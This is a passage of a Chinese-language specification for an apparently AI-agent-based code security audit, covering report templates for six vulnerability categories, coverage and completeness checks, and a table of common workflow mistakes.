    "deser": 3,
    "ssrf": 2,
    "authz": 15
  },
  "last_scan": "2026-05-31T15:30:00Z",
  "skipped": {
    "POST /myapp/api/device/import|sqli": "budget_exhausted",
    ...
  }
}
```

## Phase 5: 输出 安全审计文件/ (Markdown 报告) + 审计覆盖率.json

### 5.1 生成 Markdown 审计报告

**6 类漏洞各自输出一份 `.md` 报告**（同时保留 `.json` 机器可读格式），放置于 `安全审计文件/`：

| 文件 | 内容 | 输入来源 |
|------|------|----------|
| `SCA组件漏洞报告.md` | **组件开源漏洞报告** (CVE匹配+可达性+修复) | audit-discover 的 dependency-list.md |
| `SQL注入审计报告.md` | SQL 注入审计报告 | graph.json DAO 节点 + Mapper XML |
| `XSS审计报告.md` | XSS 审计报告 | graph.json Route + 前端项目 scan |
| `反序列化加密审计报告.md` | 反序列化/加密审计报告 | graph.json + 安全源码审计 |
| `SSRF命令注入审计报告.md` | SSRF + 命令注入审计报告 | graph.json Service 节点 |
| `越权审计报告.md` | 越权审计报告 | audit-discover 的 permissions.json |

### 5.2 Markdown 报告模板

**每份 .md 报告必须包含以下结构：**

```markdown
# <漏洞类别> 审计报告

> 审计时间: 2026-06-01 11:00 UTC
> 审计范围: N 条路由 / M 个依赖 / K 个文件
> 发现数: X (CRITICAL: A, HIGH: B, MEDIUM: C, LOW: D)

---

## 发现清单

### 🔴 CRITICAL (A项)

#### CRITICAL-001: <漏洞标题>

| 属性 | 值 |
|------|-----|
| **严重度** | CRITICAL |
| **CVE** | CVE-XXXX-XXXX (如适用) |
| **文件** | `path/to/file.java:行号` |
| **组件** | groupId:artifactId:version (如适用) |
| **漏洞类型** | SQL注入 / 反序列化 / 权限绕过 / ... |

**漏洞原因**:
<详细描述为什么会存在这个漏洞：代码中哪里出了问题，攻击者如何利用>

**受影响接口**:

| 方法 | 路径 | Controller | 影响类型 |
|------|------|-----------|:---:|
| GET | /api/user/list | UserController.list() | 直接 |
| GET | /api/user/export | UserController.export() | 间接 |
| POST | /api/user/update | UserController.update() | 直接 |

**复现步骤**:
1. <步骤1>
2. <步骤2>

**修复建议**:
<具体修复方案，包含代码示例>

---

#### CRITICAL-002: ...

### 🟠 HIGH (B项)

...（同上格式）

### 🟡 MEDIUM (C项)

...（同上格式）

### ⚪ LOW (D项)

...（同上格式）

---

## 统计摘要

| 指标 | 数值 |
|------|------|
| 总审查数 | N |
| 发现数 | X |
| 误报数 | 0 |

## 未覆盖项

| 方法 | 路径 | 未覆盖类型 | 原因 |
|------|------|-----------|------|
| POST | /api/example | sqli | budget_exhausted |
```

### 5.3 接口路径记录规则

**每项发现必须列出所有受影响接口**，区分直接影响和间接影响：

| 影响类型 | 含义 | 示例 |
|:---:|------|------|
| **直接** | 漏洞代码在该路由的调用链上 | Controller → Service → 漏洞DAO |
| **间接** | 共用同一段漏洞代码但不同入口 | 另一个 Controller 也调用同一个有漏洞的 Service |

**最小字段集**：每个受影响接口至少包含 `方法`、`路径`、`Controller/Handler`、`影响类型`。

> 若漏洞不涉及具体接口（如 SCA 组件漏洞），列出所有可达该组件的调用链入口。

### 5.4 终端统计摘要

```
✅ 安全审计完成

  总发现: 21 (🔴3 🟠9 🟡6 ⚪3)
  覆盖率: 75% (2,598/3,454)

  📁 Markdown 报告: 安全审计文件/
     SCA组件漏洞报告.md | SQL注入审计报告.md | XSS审计报告.md | 反序列化加密审计报告.md | SSRF命令注入审计报告.md | 越权审计报告.md
  📁 机器可读: 安全审计文件/
     SCA组件漏洞报告.md | SQL注入审计报告.md | XSS审计报告.md | 反序列化加密审计报告.md | ssrf.json | authz.json
  📁 覆盖率: 安全审计文件/审计覆盖率.json

  → 下一步: /audit-coverage 查看覆盖率
  → 或: /audit-export 导出 Burp/Postman 格式
```

## Phase 6: 产出质量检查

> **在 6 份审计报告生成完毕后，必须执行以下检查。发现问题先制定方案给用户选择，再修复。**

### 6.1 覆盖范围检查

| 检查项 | 方法 | 通过条件 |
|--------|------|----------|
| 漏洞类型覆盖 | 检查 6 个 findings 文件是否均生成 | 6/6 文件存在且非空 |
| 严重度分布 | 统计 CRITICAL/HIGH/MEDIUM/LOW 数量 | 至少有 HIGH+ 发现（除非项目确实安全） |
| 接口覆盖 | 审计路由数 vs 总路由数 | ≥ 80% |

**不通过时**:

```
⚠️ 覆盖范围检查未通过:

   XSS: 仅覆盖 46% (500/1087), SSRF: 仅 27% (100/369)
   → 原因: 扫描范围不足

   修复方案:
   ○ A. 补审未覆盖类型 (Recommended) — 调用 /audit-scan --type xss --type ssrf
   ○ B. 仅补审覆盖率 < 40% 的类型 (SSRF)
   ○ C. 暂不补审 — 记录到 skipped,后续跟进
```

### 6.2 完整性检查

| 检查项 | 方法 | 阈值 | 动作 |
|--------|------|:---:|------|
| SQLi 审计 | 是否检查了所有 DAO/Mapper XML | DAO数 vs 审计数 | < 90% → 警告 |
| XSS 审计 | 是否扫描了所有前端项目 | 前端项目数 vs 扫描数 | < 4 → 警告 |
| SSRF 审计 | 是否扫描了所有 Service | Service数 vs 扫描数 | < 80% → 警告 |
| AuthZ 审计 | 是否分析了所有安全组件 | Filter+Interceptor 数 ≥ 实际数 | < 100% → 警告 |

### 6.3 提取逻辑检查

| 检查项 | 异常信号 |
|--------|----------|
| **漏洞原因** | 描述中不含具体代码行号或字段名 |
| **受影响接口** | finding 的受影响接口数 = 0 |
| **修复建议** | 描述为纯文本而无代码示例 |
| **误报风险** | 同文件同类型发现 > 5 条（可能是模式误匹配） |

**不通过时**:

```
⚠️ 提取逻辑检查未通过:

   3 条 finding 缺少受影响接口, 2 条无代码行号
   → 原因: Agent 分析不完整

   修复方案:
   ○ A. 自动补充 — 从 routes.json 查找关联路由补全 (Recommended)
   ○ B. 手动补充 — 打开 finding 文件手动填写
```

### 6.4 用户确认

```
✅ 审计质量检查完成

   覆盖范围: ✅ 6/6 类型 | 覆盖率 100% (含补审)
   完整性:   ✅ SQLi 208/208 | XSS 4/4 前端 | AuthZ 7/7 组件
   提取逻辑: ✅ 25 发现均有接口+代码+修复

   → 产出已写入 安全审计文件/
```

## Common Mistakes

| 错误 | 正确做法 |
|------|----------|
| graph.json 或 routes.json 不存在仍执行 | 必须检查前置条件，缺失则引导执行对应 Skill |
| 6 个 Agent 串行执行 | 全部从独立裁剪的上下文启动，并行调度 |
| 统一模型时 6 Agent 全量并行 | 同模型并发有 API 限流风险，应启用分批策略 (每批 2-3 个，间隔 30s) |
| 所有审计类型都用同一模型 | SCA 用 Haiku 足够，SQL注入/越权/反序列化需 Opus 深度推理 |
| 子 Agent 调用不传 model 参数 | 按用户配置传入对应模型: `agent(prompt, { model: "opus" })` |
| 子 Agent prompt 包含全量代码 | 主 Agent 必须裁剪，每个 Agent ≤3 万字符 |
| 不去重导致同一漏洞重复报告 | 按 (file, line, type) 去重，受影响路由合并 |
| 覆盖率计算忽略 n/a | n/a = 该路由不适用此漏洞类型，不计入分母 |
| 补审无限循环 | 最多 2 轮补审，每轮 ≤10 条 |
| 超出预算不标记 | skipped 项必须在 审计覆盖率.json 中记录原因 |
| 用户未指定模型时不询问 | Phase 0 必须让用户选择模型分配策略 |
| **仅输出 JSON 不生成 Markdown 报告** | **必须同时生成 .md 和 .json 两种格式，.md 给人阅读，.json 给程序处理** |
| **发现不列出受影响接口路径** | **每项发现必须包含完整受影响接口表格 (方法+路径+Controller+影响类型)** |
| **漏洞原因描述过于简单** | **必须详细描述: 代码哪里出问题 → 攻击者如何利用 → 影响范围** |
